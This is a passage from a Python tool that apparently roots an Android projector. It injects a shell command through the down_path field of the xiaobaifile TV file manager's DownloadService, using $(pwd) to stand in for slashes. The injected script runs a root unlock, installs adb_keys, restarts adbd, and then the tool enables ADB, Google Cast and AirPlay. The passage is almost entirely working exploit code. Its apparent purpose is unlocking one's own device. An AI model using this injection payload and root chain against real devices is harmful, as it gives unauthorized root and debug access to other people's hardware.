        #    down_path has no extra '/' in the filename; $(pwd) expands to '/'
        #    inside the sh -c "chmod 775 <path>" command.
        payload = (
            "/storage/emulated/0/Android/data/com.xiaobaifile.tv.kls/cache/a; "
            "sh $(pwd)storage$(pwd)emulated$(pwd)0$(pwd)unlock.sh; #"
        )
        values = [
            svc_int("down_action", 2),
            svc_str("down_url", probe_url),
            svc_str("down_path", payload),
        ]
        log("[*] triggering xbfile DownloadService shell injection...")
        wx.send(XBFILE_PACKAGE,
                "com.xiaobaifile.tv.business.download.DownloadService",
                values=values, is_service=True)

        if not http_state.event.wait(timeout=args.timeout):
            raise SystemExit(
                "projector did not request the probe URL from this computer. "
                f"Check that {local_ip}:{http_port} is reachable from the projector "
                "(firewall) or pass --local-ip/--http-port."
            )

        # 4. Wait for unlock script log.
        log("[*] waiting for root unlock script...")
        log_text = ""
        deadline = time.time() + max(20.0, args.timeout * 2)
        while time.time() < deadline:
            try:
                raw = ftp_fetch(host, args.ftp_port, "/cubelite_unlock.log", 4)
                log_text = raw.decode("utf-8", "replace")
                if "RESULT=OK" in log_text or "RESULT=ERR" in log_text:
                    break
            except Exception:
                pass
            time.sleep(0.5)

        log("----- projector log -----")
        log(log_text.strip() or "(empty)")
        log("----- end log -----")

        if "RESULT=OK" not in log_text:
            raise SystemExit(
                "unlock script did not report RESULT=OK. "
                "Projector scripts were left at /storage/emulated/0/{k,root.sh,unlock.sh}."
            )

        log("[+] root script reported success; adb_keys installed and adbd restarted")

        # Remove the temporary uploads.
        for p in ("/k", "/root.sh", "/unlock.sh", "/cubelite_unlock.log"):
            ftp_delete_quiet(host, args.ftp_port, p)

        # 5. Verify with a fresh ADB connection (or re-use existing adb server).
        if not adb:
            log("[!] adb binary not found; verify manually:")
            log(f"    adb connect {host}:{args.adb_port}")
            log("    adb devices")
            log(f"[!] ADB consent UI was not installed; install manually: adb install -r {consent_apk}")
            log("[!] Google Cast setup was not attempted (adb binary not found)")
            log("[!] AirPlay setup was not attempted (adb binary not found)")
            return 0

        if not verify_adb(adb, host, args.adb_port, timeout=15):
            raise SystemExit(
                "root script succeeded but adb did not reach state 'device'. "
                f"Check /data/misc/adb/adb_keys and adbd, then run `adb connect {host}:{args.adb_port}`."
            )

        install_consent_ui(adb, host, args.adb_port, consent_apk)
        enable_google_cast(adb, host, args.adb_port)
        enable_airplay(adb, host, args.adb_port)
        log("[+] DONE")
        return 0
    finally:
        httpd.shutdown()
        httpd.server_close()


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        print("\ninterrupted", file=sys.stderr)
        sys.exit(130)
